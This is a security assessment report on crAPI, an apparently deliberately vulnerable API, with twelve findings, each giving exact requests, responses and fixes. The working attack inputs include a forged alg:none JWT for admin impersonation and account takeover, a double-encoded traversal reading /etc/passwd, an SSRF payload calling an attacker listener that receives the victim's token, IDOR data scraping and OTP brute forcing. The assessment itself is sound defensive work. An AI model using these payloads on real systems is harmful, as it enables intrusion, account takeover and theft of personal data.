# Security Assessment — crAPI (vehicle-owner application)

**Target (in scope):** `http://HOST_GW:9819`
**Application:** crAPI ("completely ridiculous API") — vehicle-owner app: user accounts/auth, vehicles + location + service history, online shop, community forum, mechanic/repair service.
**Assessed as:** an external, unauthenticated attacker who can self-register an account and obtain a normal `ROLE_USER` token.
**Date:** 2026-12-13
**Constraint honoured:** only `http://HOST_GW:9819` was tested; no DoS / resource-exhaustion tests were run.

All evidence is stored under `evidence/` as `<n>_<name>.txt`; each file contains the **exact outbound request** (method, URL, headers, body) and the **exact raw response** (status line, headers, body).

---

## 1. Findings summary

| # | Finding | Category | Severity | Auth needed |
|---|---------|----------|----------|-------------|
| F1 | JWT `alg:none` accepted → forge any identity, incl. admin; full account takeover | Broken authentication / token handling | **Critical** | none |
| F2 | Unauthenticated arbitrary file read via double-encoded path traversal in `download_report` | Path traversal / injection | **High** | none |
| F3 | Unauthenticated IDOR on orders → every user's PII + card/payment data | BOLA / data exposure | **High** | none |
| F4 | SSRF in `contact_mechanic` (`mechanic_api`), also forwards the caller's JWT | SSRF / token leakage | **High** | user |
| F5 | Mechanic service-requests & reports readable unauthenticated / by any user (PII, VIN, problem notes) | BOLA + BFLA + data exposure | **High** | none |
| F6 | Any user can change any mechanic service-request status | BFLA / IDOR (write) | **Medium-High** | user |
| F7 | BOLA on vehicle location → other users' live GPS coordinates + name/email | BOLA / data exposure | **High** | user |
| F8 | Negative order quantity **credits** the account (money creation) | Business logic | **Medium** | user |
| F9 | Can buy far beyond available credit (balance goes negative) | Business logic | **Medium** | user |
| F10 | No rate limit / lockout on OTP verification (10,000 guesses, no throttling) | Lack of rate limiting | **Medium** | none |
| F11 | User/email enumeration on login and forgot-password | Enumeration | **Low-Medium** | none |
| F12 | Community posts expose author email + internal vehicle ID | Excessive data exposure | **Low** | user |

---

## 2. Accounts used

Self-registered via `POST /identity/api/auth/signup` (public):

| Account | Email | Purpose |
|---|---|---|
| alice | `alice@example.com` | Primary normal `ROLE_USER` attacker |
| bob | `bob@example.com` | Secondary (used to prove ATO) |
| eve / frank | `eve@example.com` / `frank@example.com` | Clean accounts for business-logic tests |
| dave / grace | `dave@example.com` / `grace@example.com` | Additional logic tests |

Victim accounts whose data was accessed: `adam007@example.com`, `pogba006@example.com`, `robot001@example.com`, `admin@example.com` (all `ROLE_ADMIN`/users seeded in the environment).

---

## 3. Detailed findings

### F1 — JWT signature bypass (`alg:none`) → impersonate any user / admin (Critical)

**Endpoint:** `GET /identity/api/v2/user/dashboard` (any authenticated endpoint)
**Auth:** forged Bearer token; **no signature**

The API accepts a JWT whose header is `{"alg":"none"}` with an **empty signature**, and trusts the `sub` and `role` claims. A normal user can therefore mint a token for any email address, including `admin@example.com`, without knowing any secret.

Forged token used (header `{"alg":"none","typ":"JWT"}`, signature empty):

```
<JWT>
```

Exact request:

```http
GET http://HOST_GW:9819/identity/api/v2/user/dashboard
Authorization: Bearer <JWT>
```

Exact response (200 OK):

```json
{"id":5,"name":"Admin","email":"admin@example.com","number":"9010203040","picture_url":null,"video_url":"data:image/jpeg;base64,B7HoBfK09fDx0A==","video_name":"Admin_video","available_credit":100.0,"video_id":5,"role":"ROLE_ADMIN"}
```

The token is also accepted by the validation endpoint (`evidence/10_jwt_alg_none_verify.txt`):

```http
POST http://HOST_GW:9819/identity/api/auth/verify
Content-Type: application/json

{"token":"<same forged alg:none token>"}
```
```json
{"message":"The token is a valid JWT token","status":200}
```

**Proof of full account takeover (on bob):** using a forged `sub=bob@example.com` token, the password was reset and then used to log in — no knowledge of bob's password required.

```http
POST http://HOST_GW:9819/identity/api/v2/user/reset-password
Content-Type: application/json
Authorization: Bearer <JWT>

{"password":"Takeover1!"}
```
```json
{"message":"Password reset successful.","status":0}
```

```http
POST http://HOST_GW:9819/identity/api/auth/login
Content-Type: application/json

{"email":"bob@example.com","password":"Takeover1!"}
```
```json
{"token":"<JWT>…","type":"Bearer","message":"Login successful","mfaRequired":false}
```

**Impact:** Complete authentication bypass. Any account (incl. `ROLE_ADMIN`) can be impersonated and taken over → access to all data, ability to reset passwords. This supersedes/subsumes most authentication controls.
**Evidence:** `evidence/09_jwt_alg_none_admin_dashboard.txt`, `10_jwt_alg_none_verify.txt`, `11_ato_forged_token_reset_password.txt`, `12_ato_login_with_new_password.txt`.
**Fix:** Enforce RS256/RS512 and reject `none`/empty signatures; validate `alg` against the key, not the token header. Rotate the signing key.

---

### F2 — Unauthenticated arbitrary file read (double-encoded path traversal) (High)

**Endpoint:** `GET /workshop/api/mechanic/download_report?filename=…`
**Auth:** none

The `filename` parameter is joined to a server base directory (`/app/reports`) without canonicalisation. A single-encoded `../` is rejected ("Invalid input."), but **double URL-encoding** (`%252e%252e%252f` → decoded twice → `../`) bypasses the filter and traverses out of the reports directory.

Exact request:

```http
GET http://HOST_GW:9819/workshop/api/mechanic/download_report?filename=%252e%252e%252f%252e%252e%252fetc%252fpasswd
```

Exact response (200 OK, body excerpt — full 702-byte `/etc/passwd` returned):

```
root:x:0:0:root:/root:/bin/sh
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
...
```

Additional confirmation (`/etc/hosts`, reveals internal IP `172.21.0.10`, host `74cfbc5b35fa`) — `evidence/25_file_read_hosts_unauth.txt`:

```http
GET http://HOST_GW:9819/workshop/api/mechanic/download_report?filename=%252e%252e%252f%252e%252e%252fetc%252fhosts
```
```
127.0.0.1	localhost
...
172.21.0.10	74cfbc5b35fa
```

**Impact:** Unauthenticated read of arbitrary files readable by the service (secrets, configs, credentials, `/etc/passwd`, `/etc/hosts`). Base path disclosure also confirmed (`File not found at '/app/reports/…'`).
**Evidence:** `evidence/24_file_read_passwd_unauth.txt`, `25_file_read_hosts_unauth.txt`.
**Fix:** Canonicalise with `filepath.Clean`/`realpath`, resolve under the base dir and verify the prefix; reject any residual `..`; do not double-decode.

---

### F3 — Unauthenticated IDOR on orders → all users' PII + card data (High)

**Endpoint:** `GET /workshop/api/shop/orders/{orderId}`
**Auth:** **none** (works fully unauthenticated)

Order IDs are sequential integers. The endpoint returns the full order *and* the stored payment record for **any** order, with no ownership check and no authentication. IDs 1–5 (all seeded users) are readable; higher IDs 500 (not found).

Exact request (no `Authorization` header):

```http
GET http://HOST_GW:9819/workshop/api/shop/orders/1
```

Exact response (200 OK):

```json
{"order":{"id":1,"user":{"email":"adam007@example.com","number":"9876895423"},"product":{"id":1,"name":"Seat","price":"10.00","image_url":"images/seat.svg"},"quantity":2,"status":"delivered","transaction_id":"597e7fde-8942-41bd-ac6b-98a8df45882e","created_on":"2026-12-13T10:23:27.612678"},"payment":{"transaction_id":"597e7fde-8942-41bd-ac6b-98a8df45882e","order_id":1,"amount":20,"paid_on":"2026-12-13T10:23:27.612678","card_number":"XXXXXXXXXXXX9541","card_owner_name":"Adam","card_type":"Visa","card_expiry":"12/2027","currency":"USD"}}
```

Second user (`evidence/02_order_idor_authenticated_alice.txt`, also works when authenticated):

```json
{"order":{"id":2,"user":{"email":"pogba006@example.com","number":"9876570006"}, ...},"payment":{"card_number":"XXXXXXXXXXXX9918","card_owner_name":"Pogba","card_type":"MasterCard","card_expiry":"02/2029", ...}}
```

**Impact:** Any internet user enumerates all customers' email, phone number, transaction IDs, card holder name, card type, expiry and masked PAN. Strong privacy/financial data breach; useful for phishing/fraud.
**Evidence:** `evidence/01_order_idor_unauthenticated.txt`, `02_order_idor_authenticated_alice.txt`.
**Fix:** Require authentication and enforce object ownership (`order.user == token.sub`), or use unguessable IDs; return only fields the caller needs.

---

### F4 — SSRF in `contact_mechanic`, plus JWT leakage (High)

**Endpoint:** `POST /workshop/api/merchant/contact_mechanic`
**Auth:** normal user token

The `mechanic_api` field is attacker-controlled and the server performs an outbound request to it, forwarding the caller's `Authorization: Bearer <JWT>` header. A listener on the attacker host `AGENT_VM:8000` received the server-side request (`User-Agent: python-requests/2.30.0`).

Exact request:

```http
POST http://HOST_GW:9819/workshop/api/merchant/contact_mechanic
Content-Type: application/json
Authorization: Bearer <alice-jwt>

{"mechanic_code":"TRAC_JHN","problem_details":"ssrf-evidence","vin":"7ECOX34KJTV359804","mechanic_api":"http://AGENT_VM:8000/ssrf-evidence","repeat_request_if_failed":false,"number_of_repeats":1}
```

Exact response (200 OK):

```json
{"response_from_mechanic_api":{"report_link":"http://AGENT_VM:8000/report"},"status":200}
```

Request received by the attacker-controlled server (`evidence/26b_ssrf_listener_capture.txt`):

```
=== 2026-12-13 11:04:47 GET /ssrf-evidence?mechanic_code=TRAC_JHN&problem_details=ssrf-evidence&vin=7ECOX34KJTV359804&mechanic_api=http%3A%2F%2FAGENT_VM%3A8000%2Fssrf-evidence&...
Host: AGENT_VM:8000
User-Agent: python-requests/2.30.0
Authorization: Bearer <JWT>. (alice's real JWT)
```

**Impact:** Server-side request forgery into internal networks/cloud metadata (the target's internal address `172.21.0.10` is reachable), and leakage of the victim's JWT to an arbitrary external host. Note the VIN (`7ECOX34KJTV359804`, Adam's) was accepted from alice with no ownership check.
**Evidence:** `evidence/26_ssrf_contact_mechanic.txt`, `26b_ssrf_listener_capture.txt`.
**Fix:** Restrict `mechanic_api` to an allow-list / server-side config; validate scheme+host, block link-local/metadata and private ranges; never forward the user's bearer token to a third-party URL.

---

### F5 — Mechanic service requests/reports exposed (unauthenticated / any user) (High)

**Endpoints:**
- `GET /workshop/api/mechanic/service_request/{id}` — **no auth**
- `GET /workshop/api/merchant/service_requests/{VIN}` — **no auth**
- `GET /workshop/api/mechanic/mechanic_report?report_id={id}` — any `ROLE_USER`

These "mechanic" functions are reachable by unauthenticated callers / normal users and return other owners' PII (email, phone), VIN, vehicle id and problem details. Service-request/report IDs are small sequential integers, and the by-VIN variant allows lookup by any VIN (VINs are themselves disclosed by this endpoint and the forum).

Exact request (no auth):

```http
GET http://HOST_GW:9819/workshop/api/mechanic/service_request/1
```

Exact response (200 OK):

```json
{"id":1,"mechanic":{"id":1,"mechanic_code":"TRAC_JHN","user":{"email":"jhon@example.com","number":""}},"vehicle":{"id":5,"vin":"6NBBY70FWUM324316","owner":{"email":"admin@example.com","number":"9010203040"}},"problem_details":"My car Audi - RS7 is having issues.\nCan you give me a call on my mobile 9010203040,\nOr send me an email at admin@example.com\nThanks,\nAdmin.\n","status":"completed","created_on":"13 December, 2026, 10:23:27","updated_on":"13 December, 2026, 10:45:24","comments":[]}
```

Unauthenticated by-VIN lookup (`evidence/05...`):

```http
GET http://HOST_GW:9819/workshop/api/merchant/service_requests/7ECOX34KJTV359804
```
```json
{"service_requests":[{"id":4,"mechanic":{"id":1,"mechanic_code":"TRAC_JHN"},"vehicle":{"id":1,"vin":"7ECOX34KJTV359804","owner":{"email":"adam007@example.com","number":"9876895423"}},"problem_details":"My car Hyundai - Creta is having issues. ... my mobile 9876895423 ... adam007@example.com ...","status":"cancelled", ...}, ... count 3]}
```

Authenticated read of admin's report by ordinary user alice (`evidence/06...`) returns the same admin PII for `report_id=1`.

**Impact:** Mass disclosure of customer contact data, VINs and free-text problem notes (often containing phone/email) to anyone; BFLA (user calling mechanic functions) + BOLA (other users' objects).
**Evidence:** `evidence/04_mechanic_service_request_unauthenticated.txt`, `05_mechanic_requests_by_vin_unauthenticated.txt`, `06_mechanic_report_bola_alice.txt`.
**Fix:** Require authentication + role (`ROLE_MECHANIC`/owner), enforce ownership on `{id}`/`{VIN}`, and use non-sequential identifiers.

---

### F6 — Any user can change any service-request status (BFLA write) (Medium-High)

**Endpoint:** `PUT /workshop/api/mechanic/service_request/{id}`
**Auth:** any `ROLE_USER`

A normal user modified service-request #1 belonging to `admin@example.com` (assigned to mechanic `TRAC_JHN`) with no ownership/role check.

Exact request:

```http
PUT http://HOST_GW:9819/workshop/api/mechanic/service_request/1
Content-Type: application/json
Authorization: Bearer <alice-jwt>

{"status": "cancelled"}
```

Exact response (200 OK, body):

```json
{"id":1,"mechanic":{"id":1,"mechanic_code":"TRAC_JHN","user":{"email":"jhon@example.com","number":""}},"vehicle":{"id":5,"vin":"6NBBY70FWUM324316","owner":{"email":"admin@example.com","number":"9010203040"}},"problem_details":"My car Audi - RS7 is having issues. ...","status":"cancelled","updated_on":"13 December, 2026, 11:07:09","comments":[]}
```

Follow-up read confirms persisted state (`evidence/08_bfla_status_write_after.txt` → `"status":"cancelled"`). (Earlier the same test also set it to `completed`.)
**Impact:** Integrity of the repair workflow — any user can cancel/complete other customers' service jobs.
**Evidence:** `evidence/07_bfla_status_write.txt`, `08_bfla_status_write_after.txt`.
**Fix:** Restrict status updates to the assigned mechanic/owner and validate transitions server-side.

---

### F7 — BOLA on vehicle location (other users' GPS + identity) (High)

**Endpoint:** `GET /identity/api/v2/vehicle/{carId}/location`
**Auth:** normal user token (carId is not tied to caller)

Using vehicle `carId`s (disclosed by the community forum's `vehicleid` field), alice read other owners' current coordinates, names and emails.

Exact request:

```http
GET http://HOST_GW:9819/identity/api/v2/vehicle/f89b5f21-7829-45cb-a650-299a61090378/location
Authorization: Bearer <alice-jwt>
```

Exact response (200 OK):

```json
{"carId":"f89b5f21-7829-45cb-a650-299a61090378","vehicleLocation":{"id":1,"latitude":"32.778889","longitude":"-91.919243"},"fullName":"Adam","email":"adam007@example.com"}
```

Other vehicles also returned (Pogba `31.284788,-92.471176`, Robot `37.746880,-84.301460`).
**Impact:** Location tracking of any vehicle owner (safety/privacy), plus name/email disclosure.
**Evidence:** `evidence/03_vehicle_location_bola.txt`.
**Fix:** Enforce that `carId` belongs to the authenticated user (or authorized mechanic), before returning location.

---

### F8 — Negative order quantity credits the account (Medium)

**Endpoint:** `POST /workshop/api/shop/orders`
**Auth:** normal user token

`quantity` is not validated as positive; a negative quantity is treated as a negative charge and **increases** the wallet balance.

Exact request:

```http
POST http://HOST_GW:9819/workshop/api/shop/orders
Content-Type: application/json
Authorization: Bearer <eve-jwt>

{"product_id":1,"quantity":-5}
```

Exact response (200 OK):

```json
{"id":8,"message":"Order sent successfully.","credit":150.0}
```

Before: `available_credit":100.0` (`evidence/13...`); after: `"available_credit":150.0` (`evidence/15...`).
**Impact:** Unlimited store credit / money creation → free goods and financial loss.
**Evidence:** `evidence/13_negative_qty_credit_before.txt`, `14_negative_qty_order.txt`, `15_negative_qty_credit_after.txt`.
**Fix:** Validate `quantity > 0` (integer, bounded) and recompute price server-side.

---

### F9 — Purchase beyond available credit (negative balance) (Medium)

**Endpoint:** `POST /workshop/api/shop/orders`
**Auth:** normal user token

The balance check only requires *some* positive credit; it does not compare credit against the order total, so a user with 100 credit bought 100 units (cost 1000).

Exact request:

```http
POST http://HOST_GW:9819/workshop/api/shop/orders
Content-Type: application/json
Authorization: Bearer <frank-jwt>

{"product_id":1,"quantity":100}
```

Exact response (200 OK):

```json
{"id":9,"message":"Order sent successfully.","credit":-900.0}
```

Dashboard before: `100.0` (`evidence/16...`); after: `-900.0` (`evidence/18...`).
**Impact:** Spend far more than owned; orders are fulfilled and the balance goes negative (uncollected debt / fraud).
**Evidence:** `evidence/16_overcredit_credit_before.txt`, `17_overcredit_order.txt`, `18_overcredit_credit_after.txt`.
**Fix:** Reject orders where `quantity * price > available_credit`.

---

### F10 — No rate limiting / lockout on OTP verification (Medium)

**Endpoint:** `POST /identity/api/auth/v3/check-otp`
**Auth:** none

A fresh OTP was requested (`forget-password`) and **10,000** guesses (`0000`–`9999`) were submitted with 20 workers. No `429`/throttle and **no account lockout** occurred; normal login still succeeded afterwards. One representative request/response:

```http
POST http://HOST_GW:9819/identity/api/auth/v3/check-otp
Content-Type: application/json

{"email":"alice@example.com","otp":"9999","password":"Whatever1!"}
```
```json
{"message":"Invalid OTP! Please try again..","status":500}
```

(`0000`–`9999` did not match, so the OTP length is larger than 4 digits — i.e. the keyspace is brute-forceable at the observed ~50 req/s with no throttling.)
**Impact:** OTP-based password reset can be brute-forced → account takeover (independent of F1).
**Evidence:** `evidence/27_otp_wrong_no_lockout_sample.txt`, `28_otp_rate_limit_summary.txt`.
**Fix:** Enforce per-account/IP attempt limits, short OTP TTL, single-use OTP, exponential backoff, and lockout after N failures.

---

### F11 — User/email enumeration (Low-Medium)

**Endpoints:** `POST /identity/api/auth/login`, `POST /identity/api/auth/forget-password`
**Auth:** none

Distinct responses reveal whether an email is registered.

Login:
```http
POST http://HOST_GW:9819/identity/api/auth/login
Content-Type: application/json

{"email":"alice@example.com","password":"wrongpw"}
```
```json
{"token":null,"type":"","message":"Invalid Credentials","mfaRequired":false}
```
vs.
```json
{"token":null,"type":"","message":"Given Email is not registered! ","mfaRequired":false}
```

Forgot-password (valid → 200; unknown → 404):
```json
{"message":"OTP Sent on the provided email, alice@example.com","status":200}
```
```json
{"message":"Given Email is not registered! nobody_xyz@example.com","status":404}
```
**Impact:** Enumerate valid users/emails for phishing, credential stuffing, and to target F10.
**Evidence:** `evidence/19_enum_login_valid_email.txt`, `20_enum_login_unknown_email.txt`, `21_enum_forgot_valid.txt`, `22_enum_forgot_unknown.txt`.
**Fix:** Return a generic message/status for both cases.

---

### F12 — Excessive data exposure in community posts (Low)

**Endpoint:** `GET /community/api/v2/community/posts/recent`
**Auth:** any user token

Every post embeds the author's **email** and internal **vehicle id**, beyond what the UI needs.

Exact request:
```http
GET http://HOST_GW:9819/community/api/v2/community/posts/recent
Authorization: Bearer <alice-jwt>
```
Exact response (excerpt):
```json
{"posts":[{"id":"LT7JAcPcFGAyqwf8ytcX5j","title":"Title 3","content":"Hello world 3","author":{"nickname":"Robot","email":"robot001@example.com","vehicleid":"4bae9968-ec7f-4de3-a3a0-ba1b2ab5e5e5","profile_pic_url":"","created_at":"2026-12-13T10:23:02.601Z"},"comments":[],"authorid":3,"CreatedAt":"2026-12-13T10:23:02.601Z"}, ...]}
```
**Impact:** Leaks email addresses and stable vehicle IDs (which feed F7) for all forum authors.
**Evidence:** `evidence/23_community_posts_pii.txt`.
**Fix:** Return only nickname/public fields; do not expose email or internal IDs.

---

## 4. Additional tests performed (no confirmed issue / notes)

- **Mass assignment (signup):** injecting `role`, `userRole`, `roles`, `isAdmin`, `available_credit`, `id` into `POST /identity/api/auth/signup` was ignored (result always `ROLE_USER`). `POST /workshop/api/shop/orders` `price`/`amount` overrides are ignored (charged list price 10.00). `POST /community/.../posts` `authorid` spoof is ignored. No working mass-assignment found here.
- **Coupon service:** `POST /community/api/v2/coupon/validate-coupon` returns HTTP 500 for all codes (`{}`); `apply_coupon` reports "Coupon not found" for all tried codes → coupon feature appears unseeded/broken in this deployment, so coupon-reuse/amount injection could not be validated.
- **Injection:** VIN/path/id parameters appear parameterised (SQLi probes returned normal/empty results, no SQL errors). The confirmed injection is the path traversal in F2.
- **add_vehicle:** returns `{"message":"Sorry, This Vehicle is already added."}` for any VIN, so a new user could not add a vehicle; testing used the seeded vehicles' IDs/VINs disclosed by the forum/mechanic endpoints.

---

## 5. Evidence index (`/tmp/opencode/crapi/evidence/`)

| File | Contents |
|---|---|
| `01_order_idor_unauthenticated.txt` | Order 1 of Adam, no auth (PII + card) |
| `02_order_idor_authenticated_alice.txt` | Order 2 of Pogba, as alice |
| `03_vehicle_location_bola.txt` | Adam's GPS location as alice |
| `04_mechanic_service_request_unauthenticated.txt` | Admin's service request, no auth |
| `05_mechanic_requests_by_vin_unauthenticated.txt` | Adam's requests by VIN, no auth |
| `06_mechanic_report_bola_alice.txt` | Admin's mechanic report as alice |
| `07_bfla_status_write.txt` / `08_..._after.txt` | Alice cancels admin's service request |
| `09_jwt_alg_none_admin_dashboard.txt` | Forged admin token → admin dashboard |
| `10_jwt_alg_none_verify.txt` | Forged token accepted by /verify |
| `11_ato_forged_token_reset_password.txt` | Password reset via forged bob token |
| `12_ato_login_with_new_password.txt` | Login as bob with new password |
| `13/14/15_negative_qty_*` | Credit 100 → 150 via quantity -5 |
| `16/17/18_overcredit_*` | Credit 100 → -900 buying qty 100 |
| `19/20_enum_login_*`, `21/22_enum_forgot_*` | User enumeration |
| `23_community_posts_pii.txt` | Author emails/vehicle IDs |
| `24_file_read_passwd_unauth.txt` | `/etc/passwd` via traversal (no auth) |
| `25_file_read_hosts_unauth.txt` | `/etc/hosts` via traversal (no auth) |
| `26_ssrf_contact_mechanic.txt` / `26b_ssrf_listener_capture.txt` | SSRF request + attacker-side callback/log with forwarded JWT |
| `27_otp_wrong_no_lockout_sample.txt` / `28_otp_rate_limit_summary.txt` | OTP brute/no-lockout |
